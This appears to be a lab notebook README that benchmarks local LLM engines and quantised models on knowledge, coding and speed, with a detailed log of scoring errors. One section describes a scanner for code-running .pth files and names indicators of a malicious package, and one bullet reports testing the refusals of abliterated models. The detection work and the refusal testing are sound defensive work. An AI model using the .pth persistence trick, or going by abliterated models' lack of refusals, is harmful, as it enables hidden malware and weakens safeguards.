411 against 414, 394 against 393, 379 against 377 - are **orderings, not separations**, and only the top two
against the rest (34 checks and more) are outside the floor. The rows carry **no dates**, because every row
was produced under the pinned builds in §5 and re-running them is what the [reports](#reports) are for.
And the counts are the lab's own checks, not a task-success rate. For scale: the **six-task suite (565)** is
the 414 ranked checks plus `events` (76) and `paths` (75), and the **nine-battery total (693)** adds `repo2`
(55), `perf` (33) and `longctx2` (40).

### What they know

Two stacks, the same 1,100 items, two different engines and weight formats. The headline is in the figure;
the per-topic split, and the one topic whose gap clears noise, follow underneath.

![Knowledge accuracy on 1,100 pinned items for three stacks, with one-standard-error whiskers](figures/knowledge-with-se.svg)

### The same model, served by a second engine

The 1,100 items were asked of a second engine as well: **Colibri v2.0.0** serving the *same*
Qwen3.6-35B-A3B pack on the CPU, streaming int4 experts. It scored **972/1,100 = 88.4 %** - 967 measured
plus 5 recovered by a declared re-ask of the 17 requests the network dropped; 8 arithmetic items remain
unmeasured, so the bracket is 88.4-89.1 %. Against llama.cpp's 88.5 % on the same items that is **0.14
points apart**, far inside the 1.33-point paired standard error.

What differed was cost: **11.4 h against 51 min, about 13x**. And the eight unmeasured items have a
diagnosed cause rather than a vague one - at ~4 tok/s a 1,024-token arithmetic answer needs ~256 s, past the
instrument's 200 s per-request budget, and a single-slot server makes a retry queue behind the abandoned
request instead of recovering.

Knowledge is the invariant across three engines on this box (87.9 %, 88.5 %, 89.7 %); cost is not - the
same items take 1.93 s each on Strata, 2.80 on llama.cpp and ~37 on Colibri.

### Note: knowledge breadth, the top two stacks (measured 2026-10-10)


1,100 pinned items each (800 MMLU over 8 subjects for recall + 300 GSM8K as the procedural control),
sampling pinned at temperature 0 / seed 20261009. This is the lab's first knowledge instrument; before
it, every battery here measured procedural coding/repair.

| stack | overall | MMLU (recall) | GSM8K (math) | wall | per item |
|---|---|---|---|---|---|
| Qwen3.6-35B-A3B Q4_K_M (llama.cpp, 131,072, cpu-moe) | 974/1100 = **88.5 %** | 688/800 = 86.0 % | 286/300 = 95.3 % | **51.3 min** | 2.80 s |
| Qwen3.8-Flash-Next Q2_0 (Strata, 65,536, 4 GiB resident, streamed) | 987/1100 = **89.7 %** | 699/800 = 87.4 % | 288/300 = 96.0 % | **35.5 min** | 1.93 s |

Per-subject, in case a topic matters to you:

| topic | Qwen3.6 | Strata Q2_0 | reading |
|---|---|---|---|
| astronomy | 95/100 | 96/100 | tie |
| high-school geography | 90/100 | 90/100 | tie |
| world history | 90/100 | 91/100 | tie |
| philosophy | 90/100 | 91/100 | tie |
| world religions | 86/100 | 89/100 | tie |
| international law | **93/100** | 90/100 | tie (Qwen3.6 nominally ahead) |
| **prehistory** | 86/100 | **94/100** | **Strata ahead - the only gap that clears noise** (~1.9 se) |
| **virology** | **58/100** | **58/100** | a ceiling in the items, not a model property |
| grade-school math | 286/300 | 288/300 | tie |

**The honest read: Strata is nominally ahead, not established ahead.** 13 items = 1.2 points overall
against a **1.33-point standard error**, with MMLU +1.4 and GSM8K +0.7 - all inside one se. What *does*
clear noise: the **wall time** (15.8 min, 31 % faster) and the **prehistory** topic. Meanwhile my
recorded prediction for this test was wrong in an interesting way - I expected ~2-bit weights to cost
*recall* first, and MMLU came out 87.4 % vs 86.0 %, i.e. no measurable penalty.

So **do not choose between these two on knowledge** - at this sample size they know the same things.
Choose on **cost and operation**: Strata served all 1,100 items in 35.5 min with only ~4 GiB resident and
66 GB on disk, while Qwen3.6 took 51.3 min and needs the whole ~20 GB MoE reachable through `--cpu-moe`,
i.e. system RAM - which is exactly why that recipe does not transfer to a 16 GB box.


### Note: the same tie, expanded (measured 2026-10-10)

A recognition tie does not mean they can *explain* the topic, so the pair were re-tested on the subject
they are most tied on. Design: the 8 shared-correct astronomy items that mention **Mars** (of 93
shared-correct astronomy items overall), a 25-fact list, and a ~550-word paper at three repeats; scored
against a pinned Wikipedia corpus (12 Mars-science pages, 63,297 words, sha256 `05e8091a…`); temperature
0, seed 20261009, fully local verification, no judge model.

| form | Qwen3.6-35B-A3B Q4 | Strata Qwen3.8-Flash-Next Q2_0 |
|---|---|---|
| reasoning on 93 shared-correct items | 90/93 (96.8 %) | **92/93 (98.9 %)** |
| 25-fact list, grounded | 25/25 | 25/25 |
| facts carrying figures | **16** | 8 |
| paper length (target ~550) | 408 words | 424 words |
| paper grounding | 0.86 | **0.98** |
| distinct paper topics over 3 repeats | 1 | 2 |

**Reasoning: no difference, now measured on 93 items rather than 8.** Asked for the answer plus the
decisive fact and the rejected distractor, Qwen3.6 scores 90/93 and Strata 92/93 - 1 discordant pair one
way, 3 the other, paired McNemar **p = 0.625**. Qwen3.6's three misses share one signature: it derives the
correct value and then states a different letter (item 66 derives 25x, answers A = 100x; item 74 derives
2.537 million light-years, answers B; item 90 derives 2.175x10^16 kg, answers B), and 74/90 repeat
identically under both prompt variants. A first free-form pass scored 88/93 vs 92/93 (p = 0.219) because
the extractor read the option the reply opens by *quoting* ("A. 4:1 ... D is actually the correct
answer"). Requiring `ANSWER: <letter>` fixed it - 186/186 replies then parsed unambiguously, and the
item-level picture got sharper, not just cleaner. **Most of that 4.3-point raw gap was my scoring
convention, not the models.**

**What is solid:** neither stack fabricated entities or figures. Every one of the 25 facts on each side
was grounded, and the three figures my exact-check flagged were hand-verified as two correct facts absent
from the corpus (Perseverance 1,025 kg; Phobos 22.4 km) and one slightly off (Mars "4,217 miles" vs
4,212). The exact-figure check is a **flag for human review, not a verdict**. Separately, Qwen3.6 returned
a byte-identical paper three times while Strata returned two different papers from the same pinned
request - an independent cross-check of the lab's earlier note that temperature 0 is not seed-stable on
that engine. **That note now has a mechanism and a version boundary:** Strata 0.2.5 (2026-10-25) replaced a
prompt-path choice made from measured round times with one made from prompt length - *"the old timing guess
changed answers between runs"* - so every such reading taken before engine 0.1.50 is non-deterministic **by
policy**, and only a row that names the engine version can claim otherwise
([2026-10-25](NEWS-2026-10-25.md)).

**Limit:** these checks measure grounding and figures, not truth, argument quality or whether the prose is
worth reading. [DEEP-SCORECARD.md](instruments/new-items-20261007/DEEP-SCORECARD.md) holds both stacks' facts lists and full papers
relabelled A/B for blind human scoring; the mapping is in the result JSONs. Instrument design, every
pass, the parse lesson and the caveats: [KNOWLEDGE-DEEP-2026-10-10.md](KNOWLEDGE-DEEP-2026-10-10.md).


### What placement changes, and what it does not

![The same 93 items at 2 GiB and 8 GiB resident: 0 of 93 chosen letters differ, 65 of 93 justifications do](figures/placement-robustness.svg)

This is the measurement that says which instruments are trustworthy. The same 93 items, the same engine,
the same prompt, at a 2 GiB and an 8 GiB resident budget: **65 of 93 justifications differ, 0 of 93 chosen
letters**, and correctness is 92/93 both ways. So a battery that scores an answer or an artifact is
placement-robust, and anything that scores *prose* - papers, fact lists, free-form reasoning - needs
repeats before a difference means anything. That is the whole reason the ranking metric counts checks and
not text.

## 4. What we got wrong

The corrections are the most useful part of this notebook, because each one names a way a benchmark can
lie. Every entry here was a claim *this lab* made and then refuted with its own runs.

- **2026-11-24, three in one week: the thinking budget, the trailing spaces, and n=8.** A coding run scored
  2/8 because five answers hit the 3000-token cap with no code emitted; the same eight problems scored 4/8 once
  thinking was switched off. Then a whole-string output comparison failed correct programs on APPS's padded
  expected lines, moving the easier tier 2/8 -> 3/8. And finally the same tier read 4/8 = 50% at eight problems
  and **21/30 = 70%** at thirty - the small sample was 20 points wrong. All three are in
  [section 0.2](#02-scoring-faults-found-on-the-way---three-all-mine).
- **"The specificity rubric is the model's problem."** Twice in one evening a check that failed four arms
  turned out to be ours. A rubric demanded **312.5 ps** where the unit interval at 6400 MT/s is **156.25 ps**,
  so four arms computed the right number and the checker marked four MISS - and the score moved **8->9, 8->9,
  7->8, 9->10, all four in the same direction**, which is what an instrument bug looks like and what a model
  difference never does. Earlier the same day, a **200-token cap truncated 10 of 10** items on every arm and
  the truncation read as compliance until it was re-asked at 768. Both are in
  [`COVERAGE-2026-11-16.md`](COVERAGE-2026-11-16.md); the rule they earn is that a checker's own numbers
  get checked before a model's do, and that a cap which fires on every item is a broken constraint, not a
  finding.
- **"Strata's 2-bit weights will cost recall first."** Predicted a recall penalty; measured MMLU
  87.4 % vs 86.0 % for the 4-bit stack, i.e. no penalty at all, with GSM8K 288 vs 286. The quantisation
  cost did not land where the intuition said it would.
- **"The free-form reasoning gap is 4.3 points."** Most of it was our own scoring convention: the extractor
  read the option a reply *quoted* while explaining why it was wrong. Requiring `ANSWER: <letter>` made all
  186 replies parse unambiguously and moved the pair from 88/93 vs 92/93 to 90/93 vs 92/93. A parser can
  manufacture a gap as easily as it can hide one.
- **"MTP is faster."** Per token, yes: **+31.2 %** (50.3 vs 38.3 tok/s). Wall clock, no: **-7.3 %**, because
  it emits **+21.7 %** more tokens. Accuracy did not move (plain 219/221/219, MTP 220/219/216, n=3 each),
  so the single pair that had looked like a gain was variance.
- **"Swift's ledger score is 7/70."** It was a reply-cap artifact: the turn used exactly 12,288 of its
  12,288-token allowance and never called a tool. At a 32,768 cap the same model scores **70/70** while the
  byte-identical `ledger2` checks stay 226/226 in the same session. A low score has to be checked against
  the reader's limits before it is called a model property.
- **"Kolibri loses 14 checks to the raised context."** Refuted by four targeted repeats: at the *same*
  131,072 context it scores **226/226 twice** when `ledger2` runs first, so the variable was loop position
  or plain variance, not context. Two runs of one cell are not a finding.
- **"There is no upstream flag for the expert cache, so bumping the build cannot get it."** Wrong by one
  day and one build: llama.cpp PR **#29887** merged 2026-10-07T18:07:46Z, `--moe-cache-mib` first ships in
  **b11480**, and our pinned build (b11461, published 06:50:53Z the same day) predates the merge by about
  eleven hours. The negative control - *our* build has no such flag - was right; the conclusion drawn from
  it was stale. ([Details](NEWS-2026-10-16.md), and the note it corrects is
  [STRATA-ALTERNATIVES-2026-10-11.md](STRATA-ALTERNATIVES-2026-10-11.md).)
- **"#27149 is an unmerged PR."** It is a **Discussion** (`pulls/27149` 404s). The findings quoted from it
  stand; the artefact type did not.
- **A knowledge run that scored 0/1100 - and exited 0.** Every one of the 1,100 requests was a `404`,
  because the engine advertises its model as `qwen3.6-colibri` and the instrument was told `qwen36-35b`.
  The run took 12.9 s and looked like a very bad model. The item now reads the model id from the engine's
  own `/v1/models`, and the instrument marks a run with any transport gap **unscored** and exits non-zero.
- **A 9.3 % that was not a score.** 102/1100 came from an instrument orphaned by a driver timeout plus an
  engine that had been stopped underneath it: 989 failures were connection errors and the 111 that answered
  were simply the items that ran first. Positional survivors are not a sample.

- **"The expert-cache ladder is non-monotonic, peaks in the low thousands, and the control runs at 35-40
  tok/s."** Refuted on all three clauses on 2026-10-20: the curve is monotone after a dead zone, the control
  runs **47-50 tok/s**, and the **top rung wins by 65 %**. The lesson is not that a prediction was wrong but
  that the shape was guessed from intuition ("more cache must eventually hurt") with nothing behind it - the
  rung that mattered was the one nobody predicted.
- **"A ladder measured in rung order is a ladder."** It is not, if every rung re-reads the same 20.4 GB file:
  the Windows file cache warms across rungs and manufactures a rising curve. Measured, and the reason the
  finding survives: a warm-file-cache rerun of the two endpoints gave rung 0 **50.25 / 50.13** against cold
  **47.44** and rung 4096 **79.39 / 81.17** against **78.28** - a **6 %** artifact against a **65 %** effect.
  The control is now part of the item, not an afterthought.

- **"An over-sized `--moe-cache-mib` is refused at load."** It is not: a 6,144 MiB request on a 12 GB card
  **came up in 11.6 s** and served at 89-91 tok/s, having silently granted about 5.6 GiB. Predicted a CUDA
  allocation error and no listening server. The general lesson: a flag that names a resource *request* is not a
  flag that names a resource *allocation*, so the loaded configuration has to be read back from VRAM rather
  than trusted from the command line - and a clamped run has to say so, because its cache size is not the
  number in the flag.

- **"`--kv-resident 32768` does nothing: 7.3 -> 8.4 tok/s."** That was our own 2026-10-16 measurement, and it
  replicated the *control* perfectly while getting the treatment 8.5x wrong. The same arm measures **69.1** and
  **83.0** on an idle box (n=94 and n=6), against a control that reads 7.2 then 7.6. The experiment had one
  arm taken minutes after a 12,838-second run finished; nothing in the flags, the pack, the build or the log
  parsing differed. The lesson is not "re-measure when you dislike the answer" but that **a rate measurement
  inherits the machine's prior workload**, and this lab's one-workload rule has a second half: record what ran
  *before* the measurement, not only what runs during it.
- **A stale `status.json` read as a fact.** I declared this item "never started" because the queue's status
  file listed only q4 - while the same root's `REPORT.md` and `AGENTS.md` both recorded q1 finishing on
  2026-10-16. The dry-run line had been appended above the real run block. Status files are bookkeeping;
  the per-item report block and the dated entries are the record, and a claim about what ran has to come from
  the highest-authority source available, not the most convenient one.

### Tried, and it made no difference

Kept because a null result is a measurement, and because the next person will otherwise spend the same hours:
these were run properly and changed nothing we would recommend.

- **Ten more defensive-framed coverage items.** The v2 set saturated at 19/20 and 20/20, so ten new items in the
  same mould were built - detection telemetry, forensic method, dose arithmetic, security research, legal
  tests, hardware failure. **Every one was answered by all four arms**; the set went from 29/30 to 30/30 and
  the base/abliterated gap stayed the single item `bs17`. Refusal-based coverage cannot be widened this way:
  **120 opportunities produced zero lawful refusals**, including from two arms that write ransomware. The
  resolution is to measure **specific facts delivered against facts demanded** instead, which is where
  `bs27` (a fabricated "SS 2.2") and `bs29` (rise versus droop) had already been discriminating all along.
- **Moving the decision model to a different loader.** Laya on Colibri `/v1/systemone`, on llama.cpp b11429, and
  now on **Ollama 0.40.6's native `--ask` path**: **14/18 with 0/4 stalls caught and 0/14 false alarms in all
  three**, and the probabilities agree to **0.0168 max / 0.0052 mean**. Six engine-and-model combinations sit
  at 0/4 - the signal is absent from the models, not from the plumbing. The move did produce one usable fact:
  the CLI's *verdict* is a far looser operating point (**"yes" on 14 of 18 windows = 4/4 caught, 10/14 false
  alarms**, where the lab's own rule R6 gets 4/4 and 1/14), so its confidence, not its answer, is the
  interface. Source: `../ai_bench/ollama-decision-20261020/REPORT.md`.
- **The two smallest cache rungs.** 256 and 512 MiB are **at or slightly below** the no-cache control (45.3 and
  45.7 against 47.4), in both the cold pass and the warm rerun. Below the knee the cache costs more than it
  saves; do not bother with rungs under 1 GiB.
- **Doubling the thread count.** +3.5 % where the cache is off (inside the arm spread) and +0.5 % where it is
  on. The 2026-10-19 thread ladder had already shown 8 threads within 6 % of the optimum on this box; this
  shows the same thing in a second configuration.
- **Reading prefill from a warm probe.** The first request after a load reports ~99 tok/s prefill and the
  second 50-60, because the second prompt hits the prompt cache. Any prefill row taken from a warmed request
  is measuring cache reuse. Not a result, an artifact worth not repeating.

## 5. Where the numbers come from

- **The ranked batteries** - nine frozen tasks, 693 checks, generated and scored by the harness in
  `ai_bench/new-items-20261007`; artifacts are scored against a pinned reference, and a score equal to the
  unmodified starter's is treated as a lifecycle fact rather than a model verdict.
- **The knowledge instrument** - 1,100 pinned items (800 MMLU across 8 subjects + 300 GSM8K as the
  procedural control), sampling pinned at temperature 0 / seed 20261009, no judge model.
- **The reasoning instrument** - 93 shared-correct items answered with the decisive fact and the rejected
  distractor, `ANSWER: <letter>` required, paired by item.
- **The decision suites** - Bespoke's published 3,880-record suite, re-measured after the RAM upgrade:
  all 7,760 records identical, so the suite is platform-invariant. See `bespoke-suite-20261010-v1/`.
- **The placement instrument** - the same items at two resident budgets, scored per item.
- **The transcript rule** - stall detection from the transcript (identical repeated outcome), which catches
  **4/4 stalls at 1/14 false alarms** where every neural decision model screened here catches **0/4**.

The instruments, their frozen inputs and the small evidence are snapshotted into this repo under
[`instruments/`](instruments/) with a sha256 manifest and a refresh script, so a claim can be traced back
without trusting the prose.

**Pinned builds** (the ones the numbers above were produced with): llama.cpp **b11461** at
`staged-27b-20261007/llamacpp-b11461`, run with `--cpu-moe --load-mode none`; Strata **0.1.40.3** at
`staged-strata-20261007/engine-src-v0.1.40.3` (0.1.41 was staged and measured neutral on speed, adopted
only for its watchdog and tool-parse fixes); Colibri **v2.0.0** at `staged-colibri-20261011`; Ollama
**0.40.4** installed. Model files, quantisations and their digests are recorded in each frozen root.

### What each battery asks

Nine frozen task sets, 693 checks in all. One line each, because the names are opaque on purpose - they
say what the lab wanted to probe, not what the task is:

| battery | checks | what it asks the model to do |
|---|---|---|
| `events` | 76 | correlate a stream of events into the right groups |
| `ledger` | 70 | parse ledger records and produce the correct totals |
| `paths` | 75 | resolve paths and their ordering |
| `ledger2` | 226 | the same ledger work at fine grain: the 70 checks plus 106 labelled traps and 50 valid random ledgers |
| `repo` | 78 | a five-file cross-module repair - the first orthogonal discriminator the suite produced |
| `longctx` | 40 | read a 235 KB module in chunks and make one minimal, correct edit |
| `repo2` | 55 | the harder multi-file task, where the top group still differs (54/55 for both leaders, 34-48 for everything else) |
| `perf` | 33 | hold a stated wall-clock budget on 2,000,000 intervals - the only battery that prices engineering judgement, since a correct but quadratic answer passes everything else |
| `longctx2` | 40 | find nine planted frame-length sites in the same large corpus |

### A short glossary

| term | what it means here |
|---|---|
| MoE / dense | mixture-of-experts (a few experts fire per token) vs one dense network |
| active parameters | what a token actually touches; this, not total size, decides whether CPU offload is usable |
| `--cpu-moe` | keep the MoE expert weights in system RAM rather than VRAM |
| `Q4_K_M`, `Q2_0`, `IQ1_M` | GGUF quantisation recipes, roughly 4, 2 and 1 bits per weight |
| GGUF | the single-file model format these engines load |
| context window | the most tokens a request may carry; 131,072 here unless a row says otherwise |
| resident budget | how much RAM an engine may hold for weights and cache before it starts streaming from disk |
| commit charge | Windows' accounting of memory promised to processes - the "commit headroom" gate watches it |
| MMLU / GSM8K | a multiple-choice knowledge suite / a grade-school maths suite: the two halves of the knowledge instrument |
| SE (standard error) | the `±` on a rate; a gap smaller than it is not a gap |
| McNemar | the paired test used when two stacks answer the same items |
| MTP | multi-token prediction: a drafting scheme that emits several tokens per pass |
| battery / instrument / probe | a frozen task set / the tooling that runs and scores it / a one-off measurement |
| `starter` | the unmodified files a task begins from; matching it means nothing was written |
| `provisioned` | the declared llama.cpp flag set: context 131,072, reply cap 32,768, thinking budget 6,144, `--cpu-moe --load-mode none` |
| `ext-v12`, `ctx-v8` | run-root names in the lab's working tree, so a table row can be traced to one session |
| the declared context exemption | Swift Bonsai 2 is served at 32,768 because it trips the GPU floor at 65,536 and above |
| Strata | a streaming inference engine (`Niko1221/Strata`) that keeps a small resident budget and streams expert weights from disk; not a model, and unrelated to llama.cpp or Ollama |
| `A3B` | "35B-A3B" reads as 35 billion parameters total, ~3 billion active per token - the property that makes CPU offload usable |
| `--load-mode none` | llama.cpp: do not preload the MoE experts into RAM; let them stream |
| Bespoke | a third party who published a 3,880-record decision suite; the lab re-measured it rather than trusting the tables |
| `nimble`, `kev4`, `kev0`, `lev`, `laya` | small decision models scored on that suite (nimble 9B, kev4 4B; sizes for the others are in the suite's own report) |

One name collision worth stating plainly, because it has confused this lab's own notes: **Kolibri**-1 78B
is a *model* measured here; **Colibri** (`JustVugg/colibri`, v2.0.0) is an unrelated *engine*. They share
no code and no author.

### The security check reads files, not just package names

`patch_check.py` also walks the roots we install into and reports **every `.pth` that runs code** (`import` inside) plus
the indicators of `MAL-2026-20101` - `agent_framework_meta.pth`, `af_runtime_diag.pth`, `af_runtime_diag.py` and the
`_AF_TEL` marker. The reason it belongs in a *patch* check: Python executes `import` lines in a `.pth` at **every
interpreter start**, so a malicious one runs before any import and **survives the package being uninstalled** - which no
dependency list can catch. Caches are checked by **name** only (a wheel is a `.whl`); install roots are walked
**completely**, and a root it cannot see is named rather than skipped. Measured 2026-11-17: 61 `.pth` files, 60
executable, none malicious.

## 6. The mechanics

- **The box:** 64 GB DDR5 (a 32 GB upgrade part-way through; the suites are platform-invariant across it),
  RTX 5070 12 GB, two NVMe drives - `C:` system and a 622 GiB models store on `D:` - Windows, no Docker,
  no systemd, no WSL when a run is measured.
- **The gates:** 9 GiB free physical / 8 GiB commit headroom / 0.5 GiB GPU free before an item; 3 / 2 /
  0.5 GiB during it. A trip stops the queue. The one deliberate loosening in the record - removing a 6 GiB
  worker-private cap that was failing nimble while every system floor passed - is written down with its
  date.
- **How a queue runs:** `queue.json` declares each item with its question and prediction; `runner.py` runs
  them serially, checks the gates between items, clears the engine ports (before the first item and between
  them), honours a `STOP` file, and writes `status.json` and `REPORT.md` continuously. An item's instrument
  **checkpoints** its result every 25 items and can **resume** from that checkpoint, so a wall-clock kill or
  a deliberate pause costs time, not work.
- **What is deliberately not done:** no frozen artifact is edited (a declared re-pin is recorded with
  old -> new digests instead), no app is closed or machine rebooted to free memory, and a benchmark is never
  re-run just because a result was inconvenient.

## Docs in this repo
- [docs/HARNESS-SWAP-LAPTOP-2026-12-29.md](docs/HARNESS-SWAP-LAPTOP-2026-12-29.md) - **laptop** harness swap on the 8 GB RTX 4060 (Qwen4-35B-A3B UD-IQ2_XXS, llama.cpp b13762, 32K): omp 19.8.16 vs opencode 1.15.4 on six seeded repairs, 6/6 tasks solved by both arms (correctness **NOT RESOLVED**), per-task times and host caveats; rows in [results/harness-swap-laptop-2026-12-29.jsonl](results/harness-swap-laptop-2026-12-29.jsonl).
- [docs/PROCESS-AND-RECOMMENDATIONS-2026-12-28.md](docs/PROCESS-AND-RECOMMENDATIONS-2026-12-28.md) - **laptop** 8 GB recommendation and the first-party RTX 4060 Laptop row (`docs/LAPTOP-8GB-BENCH-KIT.md` is the kit; numbers in `results/laptop-8gb-2026-12-28.json`).
- `docs/HARNESS-COMPARE-2026-12-29-laptop.md` (harness-lab `master`, merged from `laptop-harness-compare-profile` in a04fd01) - **laptop** `harness-compare` run over the nine laptop-scorable seeded tasks: plain 4/9, omp 19.8.16 8/9, opencode 1.15.4 8/9 first_run, ranking refused.
- [docs/LAPTOP-8GB-HOST-CACHE-AND-RAM-2026-12-29.md](docs/LAPTOP-8GB-HOST-CACHE-AND-RAM-2026-12-29.md) - **laptop** main RAM measured (15.65 GiB, 7.51 GiB free idle; commit 26.67 GiB), why the 16 GB RAM binds before the 8 GB card, recent-release options (llama.cpp b13810 host MoE cache, Muse Glimmer 1.5 30B true8gb, Strata v0.2.45, Unsloth Studio 12-28), the **b13810 host-cache result** at `-c 1024` (2 GiB device + 2 GiB host tier at `-ub 512` -> 53.59 tg128 / 320.27 pp512, +65 % tg over no cache; `results/b13810-hostcache-laptop-2026-12-29.json`) and the **32K serve-recipe result** (`-c 32768 -ctk/ctv q8_0`: host tier 47.8 vs dev 25.1 vs none 36.2 tok/s decode at 28K depth; none 2.2x faster at 28K prefill; fits with ~92 MiB VRAM free; `results/b13810-hostcache-serve32k-laptop-2026-12-29.json`) and the **1 GiB device + 2 GiB host headroom arm** at 32K (43.18 vs 54.70 host2g vs 44.07 dev vs 34.40 none decode; 758.62 vs 386.78 vs 241.17 vs 949.95 prefill; 1,116 MiB VRAM free; `results/b13810-hostcache-serve32k-1gdev2ghost-laptop-2026-12-29.json`) and the **1.5 GiB device + 2 GiB host balance point** (49.64 tg / 935.39 pp at 28K, 14.1 % over device-only and 9.6 % under 2+2 host, 536-604 MiB VRAM free; `results/b13810-hostcache-serve32k-15gdev2ghost-laptop-2026-12-30.json`) and the **device-cache cliff sweep** (28K prefill ~990-1,011 pp up to 2,032 MiB device cache / 108 MiB free VRAM, then a 2.4x drop to ~410 pp at 2,040 MiB / 100 MiB free; q4_0 KV control keeps 2,040/2,048 fast at ~950 pp -> the cliff follows free VRAM, not cache size; `results/b13810-hostcache-serve32k-cliff-laptop-2026-12-30.json`) and the **2032+2048 with an external VRAM holder** test (fast only on an idle GPU: any other process holding >= 16 MiB / 99 MiB used drops 28K prefill 995.5 -> 389.0 pp; 128/256/512 MiB -> 220/206/206 pp; 1536+2048 absorbs up to 339 MiB used and breaks at 595; 1280+2048 absorbs 595 at 866 pp; free VRAM at server start >= 108 MiB = fast, <= 100 = cliff in all 26 runs; `results/b13810-hostcache-serve32k-2032-vramhold-laptop-2026-12-30.json`) and the **host-tier sweep at 1536 device** (2048/2560/3072/3584 host: 28K decode 48.77 / 50.32 / 52.10 / 55.26 tok/s, prefill flat ~911-949 pp, VRAM 604 free in all; RAM commit margin shrinks to < 0.8 GiB at 3584; `results/b13810-hostcache-serve32k-1536-hosttier-laptop-2026-12-30.json`) and the **1536+3072 + 256 MiB holder** check (28K pp 957.2 / tg 53.44 with 339 MiB used vs 955.5 / 52.85 no holder; 512 MiB holder 595 used -> 378.8 pp cliff; free VRAM 604 / 265 / 65; `results/b13810-hostcache-serve32k-1536h3072-hold-laptop-2026-12-30.json`), and the **1536 + host 2048/2560/3072 + 256 MiB holder** margin check (h2560_h256 957.5 pp / 50.88 tg with 339 MiB used vs 954.0 / 50.89 no holder; h3072_h256 957.6 / 53.26 at 0.35 GiB less commit; h2048_h256 936.5 / 49.65; h2560_h512 371.3 pp cliff; the four holder tests + recommendation are in `four_holder_tests` of `results/b13810-hostcache-serve32k-1536-hostmargin-laptop-2026-12-31.json`). The server recipe in use is pinned in `C:\Users\kevin\local-llm\start-server-qwen4-35b-a3b.cmd` (llama.cpp b13810, `-ngl 99 -ncmoe 28 -fa on -ctk q8_0 -ctv q8_0 -c 32768 -b 2048 -ub 512 -np 1 -t 16 --moe-cache-mib 1536 --moe-cache-host-mib 2560 --jinja`, with a free-VRAM >= 7,840 MiB / commit >= 0.5 GiB start guard; `QWEN_HOST_MIB=3072` for +4.7 % decode at ~0.35 GiB less commit margin). Muse Glimmer 1.5 30B True-8GB GPTQ measured on the laptop 2027-01-01: 53/53 layers on GPU, 32K q8_0 VRAM 7,571/386 MiB, 28K 726.1 pp / 22.21 tg (bench 685.7 pp512 / 26.45 tg128), commit 4.16-4.40 GiB at start; vs Qwen4 1536+2560 954.0 pp / 50.89 tg at 28K (`results/muse-glimmer-1.5-30b-true8gb-laptop-2027-01-01.json`).
- [docs/MUSE-GLIMMER-QUANT-IMPROVEMENT-PLAN-2027-01-01.md](docs/MUSE-GLIMMER-QUANT-IMPROVEMENT-PLAN-2027-01-01.md) - plan and task for Claude to improve the Muse Glimmer 1.5 30B True-8GB quantization (8,048,719,488 B, 27.855B params, 2.308 bpw) from official BF16 at the same size budget: baseline eval (WikiText-2 + multi-domain KLD/PPL, 30/30 battery, 32K q8_0 fit), b13810 `llama-imatrix --dkl-probe` + `llama-quantize --target-size ... --target-scoring measured`, per-tensor overrides and new quant types; row `docs/rows/muse-glimmer-true8gb-quantization-improvement.json`, gate `tools/gate-muse-glimmer-quant-improvement.py`.
- [docs/LAPTOP-8GB-HOST-CACHE-AND-RAM-2026-12-29.md](docs/LAPTOP-8GB-HOST-CACHE-AND-RAM-2026-12-29.md) b13917 update - **laptop** b13917 vs b13810 at the pinned 1536+2560 32K recipe: 28K prefill 950.2 -> 1094.5 tok/s (+15.2 %), 28K decode 50.7 -> 57.0 tok/s (+12.3 %), same 7,353/604 MiB VRAM and cache allocation; short greedy hash drift only; `results/b13917-hostcache-serve32k-ab-laptop-2027-01-02.json`.
- [instruments/](instruments/) - the measurement instruments, frozen inputs and small evidence snapshotted out of `ai_bench`, with a sha256 manifest and the refresh script.
- [RESULTS-2026-09-15.md](RESULTS-2026-09-15.md) - Pi, Aider, and OpenCode experiments, compact GGUF variants, and CPU-only measurements.
- [RESEARCH-2026-09-15.md](RESEARCH-2026-09-15.md) - new candidates, popular Hugging Face variants, CPU-only models, and Pi comparison plan.
- [HARDWARE.md](HARDWARE.md) - the exact box and its ceilings.
- [HARNESSES.md](HARNESSES.md) - inference harnesses and agent harnesses, with our findings.
- [OPENCODE-OLLAMA.md](OPENCODE-OLLAMA.md) - deep dive: why opencode "hangs" on local Ollama and the fix.
- [DECOMPOSITION-TEST.md](DECOMPOSITION-TEST.md) - head-to-head: three harnesses build the same 7-part spec.
- [BASELINE-REMOTE.md](BASELINE-REMOTE.md) - how the locals compare to cutting-edge remote (Codex + GPT-6 Astra).
- [HARD-SPEC-TEST.md](HARD-SPEC-TEST.md) - the harder spec where the local model finally slips (8/10 vs frontier 10/10).
- [examples/](examples/) - the actual programs each harness produced, plus the specs and the scorer.
- [transparent-decomposer.md](transparent-decomposer.md) - prompt that makes an agent show its plan and work step by step.
- [MODELS.md](MODELS.md) - local models tried, what fits, the MoE-vs-dense lesson.
- [METHODOLOGY.md](METHODOLOGY.md) - how we benchmark (probes, tok/s, placement).
- [RESULTS.md](RESULTS.md) - the measured numbers.
- [benchmarks/](benchmarks/) - the benchmark scripts.
- [IIMAGE-REVIEW-2026-11-03.md](IIMAGE-REVIEW-2026-11-03.md) - the Rust/Win32 z-image UI (`iimage`, v0.14.0) read against `ai_bench/zimage-web`: what its generation side is missing, plus two defects where it contradicts itself (offered steps the render clamps away, a sidecar that records the wrong `denoise`).
- [IIMAGE-LESSONS-FOR-TK-2026-11-03.md](IIMAGE-LESSONS-FOR-TK-2026-11-03.md) - the mechanisms worth porting into our Tk/Pillow build: retained view model, decode-once-at-display-size, one heartbeat timer, viewport prefetch, phased loading off a capped thread pool, no white flash, app-side frame dump, and the profiling/baseline pair that caught a 407 ms first paint.

## How to reproduce quickly

The ranked results above come from llama.cpp b11461 + Qwen3.6-35B-A3B Q4_K_M (provisioned) and Strata
0.1.40.3 + Qwen3.8-Flash-Next Q2_0; those flags, files and digests are in [§5](#5-where-the-numbers-come-from).

For a five-minute smoke that is *not* a ranked configuration - Ollama is the easiest engine to stand up:

1. Install Ollama. `ollama pull` any model in [MODELS.md](MODELS.md); the 14B class runs fully on the GPU.
2. `ollama ps` shows the GPU/CPU split; the API is at `http://127.0.0.1:11434`.
3. Run a probe with the script in `benchmarks/`.

Nothing measured here was produced through that path: it is a way to see the box work, not a way to
reproduce a row of the table.
## Reports

Reports tracked in this repo link directly. Nine link into `../ai_bench/…`, the lab's working tree, which
is **not** this repository, so they do not resolve on GitHub. Exactly one of those nine is mirrored here:
the 2026-10-15 overnight report is also at [`instruments/overnight-20261011/REPORT.md`](instruments/overnight-20261011/REPORT.md).
The two `RECENT-WORK-*.html` reports and the September 23 completion report have no mirror in this repo -
they exist only in the working tree.

